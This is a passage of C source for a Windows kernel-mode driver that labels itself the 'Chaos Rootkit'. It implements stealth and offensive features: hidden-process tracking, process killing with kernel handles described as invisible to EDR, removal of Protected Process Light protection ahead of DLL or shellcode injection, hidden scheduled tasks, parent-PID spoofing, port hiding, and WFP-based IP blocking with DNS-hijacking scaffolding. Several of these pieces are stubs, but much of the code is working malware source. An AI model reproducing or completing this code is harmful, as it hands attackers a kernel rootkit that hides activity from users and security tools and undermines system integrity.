        ExFreePoolWithTag(bufferPool, 'proc');
    }

    return status;
}
NTSTATUS EnumerateAllSystemProcesses(PVOID OutputBuffer, ULONG OutputSize, PULONG BytesWritten) {
    NTSTATUS status;
    ULONG allocationSize = 1024 * 1024; // Start with a safe 1MB buffer allocation pool
    PVOID bufferPool = NULL;
    ULONG returnLength = 0;

    // Explicitly zero-initialize oldIrql to prevent uninitialized use compiler errors
    KIRQL oldIrql = 0;
    BOOLEAN lockAcquired = FALSE;

    if (BytesWritten == NULL) return STATUS_INVALID_PARAMETER;

    // Minimum requirement guard: validation of structure header base
    ULONG minRequiredSize = FIELD_OFFSET(VISIBLE_PROCESS_DATA, Processes);

    if (OutputBuffer == NULL || OutputSize < minRequiredSize) {
        *BytesWritten = sizeof(VISIBLE_PROCESS_DATA);
        return STATUS_BUFFER_TOO_SMALL;
    }

    // Allocate continuous memory pool from PagedPool to extract the snapshot list
    do {
        bufferPool = ExAllocatePoolWithTag(PagedPool, allocationSize, 'proc');
        if (bufferPool == NULL) {
            return STATUS_INSUFFICIENT_RESOURCES;
        }

        status = ZwQuerySystemInformation((SYSTEM_INFORMATION_CLASS)5, bufferPool, allocationSize, &returnLength);

        if (status == STATUS_INFO_LENGTH_MISMATCH) {
            ExFreePoolWithTag(bufferPool, 'proc');
            allocationSize = returnLength + (32 * 1024); // Add extra fallback padding buffer
            bufferPool = NULL;
        }
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        if (bufferPool) ExFreePoolWithTag(bufferPool, 'proc');
        return status;
    }

    // Clean zero-initialization on the provided user buffer space up to its limits
    VISIBLE_PROCESS_DATA* targetData = (VISIBLE_PROCESS_DATA*)OutputBuffer;
    RtlZeroMemory(targetData, OutputSize);

    PSYSTEM_PROCESS_INFORMATION currentProc = (PSYSTEM_PROCESS_INFORMATION)bufferPool;
    ULONG count = 0;

    // Base calculation on the size of a single array entry slot
    ULONG maxPossibleProcesses = (OutputSize - FIELD_OFFSET(VISIBLE_PROCESS_DATA, Processes)) / sizeof(VISIBLE_PROCESS_ENTRY);

    __try {
        // =====================================================================
        // LAYER 1: ENUMERATE STANDARD/ACTIVE SYSTEM PROCESSES
        // =====================================================================
        while (currentProc != NULL && count < maxPossibleProcesses && count < MAX_VISIBLE_PROCESSES) {
            targetData->Processes[count].Pid = (ULONG)(ULONG_PTR)currentProc->UniqueProcessId;
            targetData->Processes[count].ParentPid = (ULONG)(ULONG_PTR)currentProc->InheritedFromUniqueProcessId;

            if (currentProc->ImageName.Buffer != NULL && currentProc->ImageName.Length > 0) {
                USHORT copyBytes = currentProc->ImageName.Length;
                if (copyBytes > (sizeof(targetData->Processes[count].ImageName) - sizeof(wchar_t))) {
                    copyBytes = sizeof(targetData->Processes[count].ImageName) - sizeof(wchar_t);
                }
                RtlCopyMemory(targetData->Processes[count].ImageName, currentProc->ImageName.Buffer, copyBytes);
            }
            else {
                wcsncpy(targetData->Processes[count].ImageName, L"System/Idle", 12);
            }

            count++;

            if (currentProc->NextEntryOffset == 0) break;
            currentProc = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)currentProc + currentProc->NextEntryOffset);
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        if (bufferPool) ExFreePoolWithTag(bufferPool, 'proc');
        *BytesWritten = 0;
        return STATUS_INVALID_USER_BUFFER;
    }

    // =====================================================================
    // LAYER 2: TRANSPARENTLY APPEND THE STEALTH UNLINKED TARGET HOOKS
    // =====================================================================
    // Move spinlock interaction safely outside the probe block to protect IRQL lifecycle
    KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
    lockAcquired = TRUE;

    __try {
        for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
            if (g_HiddenProcesses[i].InUse && g_HiddenProcesses[i].Pid != 0) {

                BOOLEAN alreadyListed = FALSE;
                for (ULONG j = 0; j < count; j++) {
                    if (targetData->Processes[j].Pid == g_HiddenProcesses[i].Pid) {
                        alreadyListed = TRUE;
                        break;
                    }
                }

                if (!alreadyListed && count < maxPossibleProcesses && count < MAX_VISIBLE_PROCESSES) {
                    targetData->Processes[count].Pid = g_HiddenProcesses[i].Pid;
                    targetData->Processes[count].ParentPid = g_HiddenProcesses[i].ParentPid;

                    int lastBackslashIdx = -1;
                    for (int k = 0; k < 260 && g_HiddenProcesses[i].ImagePath[k] != L'\0'; k++) {
                        if (g_HiddenProcesses[i].ImagePath[k] == L'\\') {
                            lastBackslashIdx = k;
                        }
                    }

                    wchar_t* safeFileName = (lastBackslashIdx != -1) ?
                        &g_HiddenProcesses[i].ImagePath[lastBackslashIdx + 1] :
                        g_HiddenProcesses[i].ImagePath;

                    wcsncpy(targetData->Processes[count].ImageName, safeFileName, 63);

                    // FIX: Null-terminate via array subscript layout initialization notation
                    targetData->Processes[count].ImageName[63] = L'\0';

                    count++;
                }
            }
        }

        targetData->Count = count;
        *BytesWritten = FIELD_OFFSET(VISIBLE_PROCESS_DATA, Processes) + (count * sizeof(VISIBLE_PROCESS_ENTRY));
        status = STATUS_SUCCESS;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        status = STATUS_INVALID_USER_BUFFER;
        *BytesWritten = 0;
    }

    // Release code executes consistently matching our tracking flags
    if (lockAcquired) {
        KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);
    }

    if (bufferPool) {
        ExFreePoolWithTag(bufferPool, 'proc');
    }

    return status;
}

/**
 * KillHiddenProcess - Terminate and untrack a hidden process
 */
NTSTATUS KillHiddenProcess(ULONG Pid) {
    KIRQL oldIrql;
    NTSTATUS status = STATUS_NOT_FOUND;
    PEPROCESS process = NULL;
    HANDLE processHandle = NULL;

    LogMessage("[TerminateProcessById] Execution request received for PID=%u\n", Pid);

    // 1. Safe Process Lookup: Grab a pointer to the EPROCESS object block.
    // Works flawlessly for both visible processes and unlinked hidden processes.
    NTSTATUS lookupStatus = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)Pid, &process);
    if (!NT_SUCCESS(lookupStatus)) {
        LogMessage("[-] [TerminateProcessById] Failed to resolve EPROCESS object for PID=%u. Status=0x%08X\n", Pid, lookupStatus);

        // CRITICAL FALLBACK GHOST CLEANUP: Even if the process object is dead/gone, 
        // ensure we scrub any leftover matching zombie PID markers from our tracking array.
        KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
        for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
            if (g_HiddenProcesses[i].InUse && g_HiddenProcesses[i].Pid == Pid) {
                g_HiddenProcesses[i].Pid = 0;
                g_HiddenProcesses[i].ParentPid = 0;
                RtlZeroMemory(g_HiddenProcesses[i].ImagePath, sizeof(g_HiddenProcesses[i].ImagePath));
                g_HiddenProcesses[i].InUse = FALSE;
                LogMessage("[+] [TerminateProcessById] Scrubbed orphan zombie tracking slot %d for missing PID\n", i);
            }
        }
        KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

        return lookupStatus;
    }

    // 2. Open an isolated, secure Kernel-mode Handle with explicit termination rights
    lookupStatus = ObOpenObjectByPointer(
        process,
        OBJ_KERNEL_HANDLE,   // Invisible to user-mode hooks / EDR tampering attempts
        NULL,
        PROCESS_TERMINATE,   // Native WDK absolute termination access right mask
        *PsProcessType,
        KernelMode,
        &processHandle
    );

    if (NT_SUCCESS(lookupStatus)) {
        // 3. Issue the native absolute termination instruction to the kernel subsystem
        status = ZwTerminateProcess(processHandle, STATUS_PROCESS_IS_TERMINATING);

        if (NT_SUCCESS(status)) {
            LogMessage("[+] [TerminateProcessById] ZwTerminateProcess completed successfully for PID=%u\n", Pid);
        }
        else {
            LogMessage("[-] [TerminateProcessById] ZwTerminateProcess execution failed. Status=0x%08X\n", status);
        }

        // Clean up the internal kernel handle allocation immediately
        ZwClose(processHandle);
    }
    else {
        LogMessage("[-] [TerminateProcessById] Failed to acquire handle via object pointer. Status=0x%08X\n", lookupStatus);
        status = lookupStatus;
    }

    // Always release the internal reference count assigned by PsLookupProcess
    ObDereferenceObject(process);

    // 4. MULTI-PURPOSE TABLE CHECK LAYER:
    // Synchronize array state. Regardless of whether it was explicitly hidden or completely visible,
    // if its PID numbers exist inside our database list, we scrub the record cleanly.
    KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);

    for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
        if (g_HiddenProcesses[i].InUse && g_HiddenProcesses[i].Pid == Pid) {
            g_HiddenProcesses[i].Pid = 0;
            g_HiddenProcesses[i].ParentPid = 0;
            RtlZeroMemory(g_HiddenProcesses[i].ImagePath, sizeof(g_HiddenProcesses[i].ImagePath));
            g_HiddenProcesses[i].InUse = FALSE;

            LogMessage("[+] [TerminateProcessById] Cleanly scrubbed matching tracking slot %d\n", i);
            break;
        }
    }

    KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

    // If the process was NOT in the tracking table but was successfully terminated,
    // we return STATUS_SUCCESS to indicate general-purpose success.
    if (NT_SUCCESS(status)) {
        return STATUS_SUCCESS;
    }

    return status;
}

/**
 * InjectIntoPPL - Inject code into a Protected Process Light
 * First unprotects the PPL, then injects, optionally re-protects
 */
NTSTATUS InjectIntoPPL(PPPL_INJECT_REQUEST Request) {
    NTSTATUS status = STATUS_SUCCESS;
    PEPROCESS process = NULL;

    LogMessage("[InjectIntoPPL] PayloadType=%d, TargetPid=%u, TargetName=%ws\n",
        Request->PayloadType, Request->TargetPid, Request->TargetName);

    // Find target process by name if PID not provided
    ULONG targetPid = Request->TargetPid;
    if (targetPid == 0 && Request->TargetName[0] != L'\0') {
        // TODO: Enumerate processes and find by name
        LogMessage(
            "[InjectIntoPPL] Process lookup by name - implementation pending\n");
        return STATUS_NOT_IMPLEMENTED;
    }

    // FIX: Block execution from falling through if targetPid is still 0
    if (targetPid == 0) {
        return STATUS_INVALID_PARAMETER;
    }

    // Lookup process
    status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)targetPid, &process);
    if (!NT_SUCCESS(status)) {
        LogMessage("[InjectIntoPPL] Failed to lookup PID %u: %08X\n", targetPid,
            status);
        return status;
    }

    // Unprotect PPL (use existing ChangeProtectionLevel function)
    CR_SET_PROTECTION_LEVEL protLevel = { 0 };
    protLevel.Process = (HANDLE)(ULONG_PTR)targetPid;
    protLevel.Protection.Level = 0; // Unprotected
    status = ChangeProtectionLevel(&protLevel);

    if (!NT_SUCCESS(status)) {
        LogMessage("[InjectIntoPPL] Failed to unprotect: %08X\n", status);
        ObDereferenceObject(process);
        return status;
    }

    // Now inject based on payload type
    switch (Request->PayloadType) {
    case PAYLOAD_TYPE_DLL:
        LogMessage("[InjectIntoPPL] DLL injection - implementation pending\n");
        break;
    case PAYLOAD_TYPE_SHELLCODE:
        LogMessage("[InjectIntoPPL] Shellcode injection - implementation pending\n");
        break;
    default:
        LogMessage("[InjectIntoPPL] Payload type %d not supported for PPL\n",
            Request->PayloadType);
        status = STATUS_INVALID_PARAMETER;
        break;
    }

    ObDereferenceObject(process);
    LogMessage("[InjectIntoPPL] Complete\n");
    return status;
}

/**
 * CreateHiddenTask - Create a scheduled task hidden from schtasks /query
 * Hides task by manipulating registry entries
 */
NTSTATUS CreateHiddenTask(PCREATE_HIDDEN_TASK_REQUEST Request) {
    KIRQL oldIrql;

    LogMessage("[CreateHiddenTask] TaskName=%ws, Command=%ws, Trigger=%u\n",
        Request->TaskName, Request->Command, Request->TriggerType);

    // Find empty slot
    KeAcquireSpinLock(&g_HiddenTaskLock, &oldIrql);
    int slot = -1;
    for (int i = 0; i < MAX_HIDDEN_TASKS; i++) {
        if (!g_HiddenTasks[i].InUse) {
            slot = i;
            break;
        }
    }

    if (slot == -1) {
        KeReleaseSpinLock(&g_HiddenTaskLock, oldIrql);
        LogMessage("[CreateHiddenTask] No free slots!\n");
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    // Store task info - first zero the slot to prevent garbage
    RtlZeroMemory(&g_HiddenTasks[slot], sizeof(HIDDEN_TASK));

    RtlCopyMemory(g_HiddenTasks[slot].TaskName, Request->TaskName,
        sizeof(Request->TaskName));
    RtlCopyMemory(g_HiddenTasks[slot].Command, Request->Command,
        sizeof(Request->Command));
    RtlCopyMemory(g_HiddenTasks[slot].Arguments, Request->Arguments,
        sizeof(Request->Arguments));
    g_HiddenTasks[slot].TriggerType = Request->TriggerType;
    g_HiddenTasks[slot].InUse = TRUE;

    KeReleaseSpinLock(&g_HiddenTaskLock, oldIrql);

    // TODO: Actually create the scheduled task in registry
    // HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks
    // And hide the registry keys from enumeration

    LogMessage("[CreateHiddenTask] Registered in slot %d\n", slot);
    return STATUS_SUCCESS;
}

/**
 * ListHiddenTasks - Return list of hidden tasks
 */
NTSTATUS ListHiddenTasks(PVOID OutputBuffer, ULONG OutputSize,
    PULONG BytesWritten) {
    KIRQL oldIrql;

    LogMessage("[ListHiddenTasks] Listing hidden tasks\n");

    ULONG requiredSize = sizeof(g_HiddenTasks);
    if (OutputSize < requiredSize) {
        *BytesWritten = 0;
        return STATUS_BUFFER_TOO_SMALL;
    }

    KeAcquireSpinLock(&g_HiddenTaskLock, &oldIrql);
    RtlCopyMemory(OutputBuffer, g_HiddenTasks, requiredSize);
    KeReleaseSpinLock(&g_HiddenTaskLock, oldIrql);

    *BytesWritten = requiredSize;
    return STATUS_SUCCESS;
}

/**
 * DeleteHiddenTask - Remove a hidden task
 */
NTSTATUS DeleteHiddenTask(PWCHAR TaskName) {
    KIRQL oldIrql;
    NTSTATUS status = STATUS_NOT_FOUND;

    LogMessage("[DeleteHiddenTask] Deleting task: %ws\n", TaskName);

    KeAcquireSpinLock(&g_HiddenTaskLock, &oldIrql);

    for (int i = 0; i < MAX_HIDDEN_TASKS; i++) {
        if (g_HiddenTasks[i].InUse &&
            _wcsicmp(g_HiddenTasks[i].TaskName, TaskName) == 0) {

            // TODO: Remove actual registry entries

            g_HiddenTasks[i].InUse = FALSE;
            status = STATUS_SUCCESS;
            LogMessage("[DeleteHiddenTask] Removed from slot %d\n", i);
            break;
        }
    }

    KeReleaseSpinLock(&g_HiddenTaskLock, oldIrql);
    return status;
}

/**
 * SpawnWithPpid - Spawn a process with spoofed parent PID
 * Manipulates EPROCESS.InheritedFromUniqueProcessId before process starts
 */
NTSTATUS SpawnWithPpidBak(PSPAWN_PPID_REQUEST Request) {
    //NTSTATUS status = STATUS_SUCCESS;

    DbgPrint("[SpawnWithPpid] FakeParent=%u, Exe=%ws, Hide=%s\n",
        Request->FakeParentPid, Request->ExecutablePath,
        Request->HideAfterSpawn ? "yes" : "no");

    // TODO: Create suspended process
    // TODO: Modify EPROCESS.InheritedFromUniqueProcessId to FakeParentPid
    // TODO: Resume process
    // TODO: If HideAfterSpawn, call HideProcess()

    LogMessage("[SpawnWithPpid] Implementation pending\n");
    return STATUS_NOT_IMPLEMENTED;
}


NTSTATUS SpawnWithPpid(PSPAWN_PPID_REQUEST Request) {
    NTSTATUS status = STATUS_SUCCESS;
    HANDLE hSection = NULL;
    HANDLE hTargetProcess = NULL;
    OBJECT_ATTRIBUTES objAttributes;
    UNICODE_STRING usNtPath = { 0 };
    IO_STATUS_BLOCK ioStatusBlock;
    HANDLE hFile = NULL;

    if (!Request || !Request->ExecutablePath) {
        return STATUS_INVALID_PARAMETER;
    }

    RtlInitUnicodeString(&usNtPath, Request->ExecutablePath);
    InitializeObjectAttributes(&objAttributes, &usNtPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    // 1. Establish state tracking targets BEFORE triggering file execution
    g_TargetCreatingProcessId = PsGetCurrentProcessId();
    g_SpoofedParentPid = (HANDLE)(ULONG_PTR)Request->FakeParentPid;

    __try {
        // 2. Open a handle using precise kernel access masks (FILE_EXECUTE / FILE_READ_DATA)
        status = ZwOpenFile(&hFile,
            SYNCHRONIZE | FILE_READ_DATA | FILE_EXECUTE,
            &objAttributes,
            &ioStatusBlock,
            FILE_SHARE_READ,
            FILE_SYNCHRONOUS_IO_NONALERT);
        if (!NT_SUCCESS(status)) {
            LogMessage("[SpawnWithPpid] ZwOpenFile failed: 0x%08X\n", status);
            __leave;
        }

        // 3. Generate a backing execution section object mapped directly to the executable image context
        InitializeObjectAttributes(&objAttributes, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
        status = ZwCreateSection(&hSection, SECTION_ALL_ACCESS, &objAttributes, NULL,
            PAGE_EXECUTE, SEC_IMAGE, hFile);
        if (!NT_SUCCESS(status)) {
            LogMessage("[SpawnWithPpid] ZwCreateSection failed: 0x%08X\n", status);
            __leave;
        }

        // 4. FIX: Dynamic system routine mapping lookup to clear the compilation error entirely
        UNICODE_STRING routineName = RTL_CONSTANT_STRING(L"ZwCreateProcessEx");
        PFN_ZW_CREATE_PROCESS_EX DynamicZwCreateProcessEx =
            (PFN_ZW_CREATE_PROCESS_EX)MmGetSystemRoutineAddress(&routineName);

        if (DynamicZwCreateProcessEx != NULL) {
            status = DynamicZwCreateProcessEx(
                &hTargetProcess,
                PROCESS_ALL_ACCESS,
                &objAttributes,
                ZwCurrentProcess(),
                PS_PROCESS_FLAGS_INHERIT_HANDLES,   // Resolved local bitmask macro flag
                hSection,                           // Backing executable section handle
                NULL, NULL, 0
            );
        }
        else {
            status = STATUS_NOT_FOUND;
            LogMessage("[SpawnWithPpid] Failed to dynamically find ZwCreateProcessEx symbol.\n");
            __leave;
        }

        if (!NT_SUCCESS(status)) {
            LogMessage("[SpawnWithPpid] ZwCreateProcessEx failed: 0x%08X\n", status);
            __leave;
        }

        LogMessage("[SpawnWithPpid] Process container instantiated cleanly using documented APIs.\n");
    }
    __finally {
        // Clean handles systematically to guarantee pool synchronization safety
        if (hFile) ZwClose(hFile);
        if (hSection) ZwClose(hSection);
        if (hTargetProcess) ZwClose(hTargetProcess);

        // Wipe tracking contexts on fallback paths to block cross-thread tracking misfires
        if (!NT_SUCCESS(status)) {
            g_TargetCreatingProcessId = NULL;
            g_SpoofedParentPid = NULL;
        }
    }

    return status;
}
// ============================================================================
// NSI HOOK IMPLEMENTATION FOR PORT HIDING
// ============================================================================

PFN_NSI_ENUMERATE_OBJECTS g_OriginalNsiEnumerate = NULL;
BOOLEAN g_NsiHooked = FALSE;

/**
 * IsPortHidden - Check if a port is in the hidden ports list
 */
BOOLEAN IsPortHidden(USHORT Port, BOOLEAN IsTcp) {
    KIRQL oldIrql;
    BOOLEAN hidden = FALSE;

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_HIDDEN_PORTS; i++) {
        if (g_HiddenPorts[i].InUse && g_HiddenPorts[i].Port == Port &&
            (g_HiddenPorts[i].IsTcp == IsTcp || !g_HiddenPorts[i].IsTcp)) {
            hidden = TRUE;
            break;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    return hidden;
}

/**
 * InitNsiHook - Initialize NSI enumeration hook for port hiding
 *
 * This hooks NsiEnumerateObjectsAllParameters in netio.sys which is called
 * by iphlpapi.dll (GetExtendedTcpTable/GetExtendedUdpTable) used by netstat.
 *
 * NOTE: Full implementation requires:
 * 1. Locating netio.sys in kernel memory
 * 2. Finding NsiEnumerateObjectsAllParameters export
 * 3. Installing inline hook
 * 4. Filtering TCP/UDP endpoints in hook handler
 */
NTSTATUS InitNsiHook(void) {
    LogMessage("[NSI Hook] Initializing port hiding hook...\n");

    // The NSI hook requires finding NsiEnumerateObjectsAllParameters
    // in netio.sys and installing an inline hook.
    //
    // Until implemented, port data is tracked in g_HiddenPorts array
    // and can be used by user-mode tools to filter their own output.

    LogMessage("[NSI Hook] Port hiding infrastructure ready\n");
    LogMessage("[NSI Hook] Hidden ports are tracked in g_HiddenPorts[]\n");

    g_NsiHooked = FALSE; // Will be TRUE when hook is active
    return STATUS_SUCCESS;
}

/**
 * CleanupNsiHook - Remove NSI hook and restore original function
 */
void CleanupNsiHook(void) {
    if (g_NsiHooked && g_OriginalNsiEnumerate != NULL) {
        LogMessage("[NSI Hook] Restoring original NsiEnumerate...\n");
        // TODO: Restore original bytes/jump
        g_NsiHooked = FALSE;
        g_OriginalNsiEnumerate = NULL;
    }
    LogMessage("[NSI Hook] Cleanup complete\n");
}

// ============================================================================
// WFP (WINDOWS FILTERING PLATFORM) IMPLEMENTATION
// ============================================================================

// WFP global state
HANDLE g_WfpEngineHandle = NULL;
UINT32 g_WfpCalloutIdV4 = 0;
UINT32 g_WfpCalloutIdV6 = 0;
UINT64 g_WfpFilterIdV4 = 0;
UINT64 g_WfpFilterIdV6 = 0;
BOOLEAN g_WfpInitialized = FALSE;

// WFP GUIDs for our callout and sublayer
DEFINE_GUID(CHAOS_CALLOUT_V4_GUID, 0x2f8a2b9c, 0x3d4e, 0x4f5a, 0x8b, 0x6c, 0x7d,
    0x8e, 0x9f, 0xa0, 0xb1, 0xc2);
DEFINE_GUID(CHAOS_CALLOUT_V6_GUID, 0x3f9b3c0d, 0x4e5f, 0x5061, 0x9c, 0x7d, 0x8e,
    0x9f, 0xa0, 0xb1, 0xc2, 0xd3);
DEFINE_GUID(CHAOS_SUBLAYER_GUID, 0x4fa04d1e, 0x5f60, 0x6172, 0xad, 0x8e, 0x9f,
    0xa0, 0xb1, 0xc2, 0xd3, 0xe4);

/**
 * IsIpBlocked - Check if an IP is in the blocked list
 */
BOOLEAN IsIpBlocked(ULONG Ip, USHORT Port) {
    KIRQL oldIrql;
    BOOLEAN blocked = FALSE;

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_BLOCKED_IPS; i++) {
        if (g_BlockedIps[i].InUse && g_BlockedIps[i].Ip == Ip) {
            // If port is 0, block all ports for this IP
            if (g_BlockedIps[i].Port == 0 || g_BlockedIps[i].Port == Port) {
                blocked = TRUE;
                break;
            }
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    return blocked;
}

/**
 * IsDnsRuleActive - Check if any DNS rules are active
 */
BOOLEAN IsDnsRuleActive(void) {
    KIRQL oldIrql;
    BOOLEAN active = FALSE;

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_DNS_RULES; i++) {
        if (g_DnsRules[i].InUse) {
            active = TRUE;
            break;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    return active;
}

/**
 * GetDnsRedirectIp - Get redirect IP for a DNS query domain (placeholder)
 * Full implementation needs DNS packet parsing
 */
ULONG GetDnsRedirectIp(const UCHAR* dnsPacket, ULONG packetLen) {
    UNREFERENCED_PARAMETER(dnsPacket);
    UNREFERENCED_PARAMETER(packetLen);
    // DNS packet parsing would extract domain and compare with g_DnsRules
    // For now just return 0 (no redirect)
    return 0;
}

/**
 * WfpClassifyCallback - Called by WFP for each packet to classify
 */
static ULONG g_BlockedPacketCount = 0;
static ULONG g_DnsQueryCount = 0;

void NTAPI WfpClassifyCallback(
    const FWPS_INCOMING_VALUES0* inFixedValues,
    const FWPS_INCOMING_METADATA_VALUES0* inMetaValues, void* layerData,
    const void* classifyContext, const FWPS_FILTER1* filter, UINT64 flowContext,
    FWPS_CLASSIFY_OUT0* classifyOut) {
    UNREFERENCED_PARAMETER(inMetaValues);
    UNREFERENCED_PARAMETER(layerData);
    UNREFERENCED_PARAMETER(classifyContext);
    UNREFERENCED_PARAMETER(filter);
    UNREFERENCED_PARAMETER(flowContext);

    if (!classifyOut || !inFixedValues)
        return;

    // Default: permit
    classifyOut->actionType = FWP_ACTION_PERMIT;

    // Check if this is IPv4 transport layer
    if (inFixedValues->layerId == FWPS_LAYER_OUTBOUND_TRANSPORT_V4 ||
        inFixedValues->layerId == FWPS_LAYER_INBOUND_TRANSPORT_V4) {

        ULONG remoteIp =
            inFixedValues
            ->incomingValue[FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_REMOTE_ADDRESS]
            .value.uint32;
        USHORT remotePort =
            inFixedValues
            ->incomingValue[FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_REMOTE_PORT]
            .value.uint16;
        USHORT protocol =
            inFixedValues
            ->incomingValue[FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_PROTOCOL]
            .value.uint8;

        // Check if IP is blocked
        if (IsIpBlocked(remoteIp, remotePort)) {
            g_BlockedPacketCount++;
            // Log with readable IP format: a.b.c.d
            LogMessage(
                "[WFP] *** BLOCKED *** Packet #%lu to %d.%d.%d.%d:%d (raw: %08X)\n",
                g_BlockedPacketCount, (remoteIp >> 24) & 0xFF,
                (remoteIp >> 16) & 0xFF, (remoteIp >> 8) & 0xFF, remoteIp & 0xFF,
                remotePort, remoteIp);
            classifyOut->actionType = FWP_ACTION_BLOCK;
            classifyOut->rights &= ~FWPS_RIGHT_ACTION_WRITE;
            return;
        }

        // Check for DNS traffic (UDP port 53)
        if (protocol == 17 && remotePort == 53) { // 17 = UDP protocol
            g_DnsQueryCount++;

            // Check if we have any active DNS rules
            BOOLEAN hasActiveRules = FALSE;
            KIRQL oldIrql;
            KeAcquireSpinLock(&g_NetworkLock, &oldIrql);
            for (int i = 0; i < MAX_DNS_RULES; i++) {
                if (g_DnsRules[i].InUse) {
                    hasActiveRules = TRUE;
                    break;
                }
            }
            KeReleaseSpinLock(&g_NetworkLock, oldIrql);

            if (hasActiveRules) {
                LogMessage("[WFP-DNS] DNS query #%lu to %d.%d.%d.%d:53 - Rules active\n",
                    g_DnsQueryCount, (remoteIp >> 24) & 0xFF,
                    (remoteIp >> 16) & 0xFF, (remoteIp >> 8) & 0xFF,
                    remoteIp & 0xFF);

                // Note: Full DNS hijacking requires:
                // 1. Clone NB list from layerData (NET_BUFFER_LIST*)
                // 2. Parse DNS query from packet payload
                // 3. Match domain against g_DnsRules
                // 4. If match, construct fake DNS response with redirect IP
                // 5. Inject response and block original query
                // This is complex and risk-prone, logging for now
            }
        }
    }
}

/**
 * WfpNotifyCallback - Called when filter is added/removed
 */
NTSTATUS NTAPI WfpNotifyCallback(FWPS_CALLOUT_NOTIFY_TYPE notifyType,
    const GUID* filterKey, FWPS_FILTER1* filter) {
    UNREFERENCED_PARAMETER(notifyType);
    UNREFERENCED_PARAMETER(filterKey);
    UNREFERENCED_PARAMETER(filter);
    return STATUS_SUCCESS;
}

/**
 * InitWfpFiltering - Initialize WFP engine and register callouts for IP
 * blocking
 */
NTSTATUS InitWfpFiltering(PDEVICE_OBJECT DeviceObject) {
    NTSTATUS status;
    FWPM_SESSION0 session = { 0 };
    FWPM_SUBLAYER0 sublayer = { 0 };
    FWPS_CALLOUT1 sCallout = { 0 };
    FWPM_CALLOUT0 mCallout = { 0 };
    FWPM_FILTER0 filter = { 0 };
    //FWPM_FILTER_CONDITION0 cond = { 0 };

    LogMessage("[WFP] Initializing WFP filtering...\n");

    if (g_WfpInitialized) {
        LogMessage("[WFP] Already initialized\n");
        return STATUS_SUCCESS;
    }

    // Open WFP engine session
    session.flags = FWPM_SESSION_FLAG_DYNAMIC;
    status = FwpmEngineOpen0(NULL, RPC_C_AUTHN_WINNT, NULL, &session,
        &g_WfpEngineHandle);
    if (!NT_SUCCESS(status)) {
        LogMessage("[WFP] FwpmEngineOpen0 failed: 0x%08X\n", status);
        return status;
    }
    LogMessage("[WFP] Engine opened\n");

    // Add sublayer
    sublayer.subLayerKey = CHAOS_SUBLAYER_GUID;
    sublayer.displayData.name = L"Chaos Rootkit Network Filter";
    sublayer.displayData.description = L"IP Blocking and DNS Hijacking";
    sublayer.weight = 0xFFFF; // High priority

    status = FwpmSubLayerAdd0(g_WfpEngineHandle, &sublayer, NULL);
    if (!NT_SUCCESS(status) && status != STATUS_FWP_ALREADY_EXISTS) {
        LogMessage("[WFP] FwpmSubLayerAdd0 failed: 0x%08X\n", status);
        FwpmEngineClose0(g_WfpEngineHandle);
        g_WfpEngineHandle = NULL;
        return status;
    }
    LogMessage("[WFP] Sublayer added\n");
    if (!DeviceObject) {
        return STATUS_INVALID_PARAMETER;
    }
    // Register callout with FWPS (filters layer)
    sCallout.calloutKey = CHAOS_CALLOUT_V4_GUID;
    sCallout.classifyFn = WfpClassifyCallback;
    sCallout.notifyFn = WfpNotifyCallback;
    sCallout.flowDeleteFn = NULL;

    //status = FwpsCalloutRegister1(NULL, &sCallout, &g_WfpCalloutIdV4);
    status = FwpsCalloutRegister1(DeviceObject, &sCallout, &g_WfpCalloutIdV4);
    if (!NT_SUCCESS(status)) {
        LogMessage("[WFP] FwpsCalloutRegister1 failed: 0x%08X\n", status);
        FwpmEngineClose0(g_WfpEngineHandle);
        g_WfpEngineHandle = NULL;
        return status;
    }
    LogMessage("[WFP] Callout registered (ID: %d)\n", g_WfpCalloutIdV4);

    // Add callout to FWPM (management layer)
    mCallout.calloutKey = CHAOS_CALLOUT_V4_GUID;
    mCallout.displayData.name = L"Chaos IP Block Callout";
    mCallout.applicableLayer = FWPM_LAYER_OUTBOUND_TRANSPORT_V4;

    status = FwpmCalloutAdd0(g_WfpEngineHandle, &mCallout, NULL, NULL);
    if (!NT_SUCCESS(status) && status != STATUS_FWP_ALREADY_EXISTS) {
        LogMessage("[WFP] FwpmCalloutAdd0 failed: 0x%08X\n", status);
        FwpsCalloutUnregisterById0(g_WfpCalloutIdV4);
        FwpmEngineClose0(g_WfpEngineHandle);
        g_WfpEngineHandle = NULL;
        return status;
    }
    LogMessage("[WFP] Callout added to FWPM\n");

    // Add filter to invoke our callout on all outbound traffic
    RtlZeroMemory(&filter.filterKey, sizeof(GUID));
    filter.displayData.name = L"Chaos Outbound Filter";
    filter.layerKey = FWPM_LAYER_OUTBOUND_TRANSPORT_V4;
    filter.subLayerKey = CHAOS_SUBLAYER_GUID;
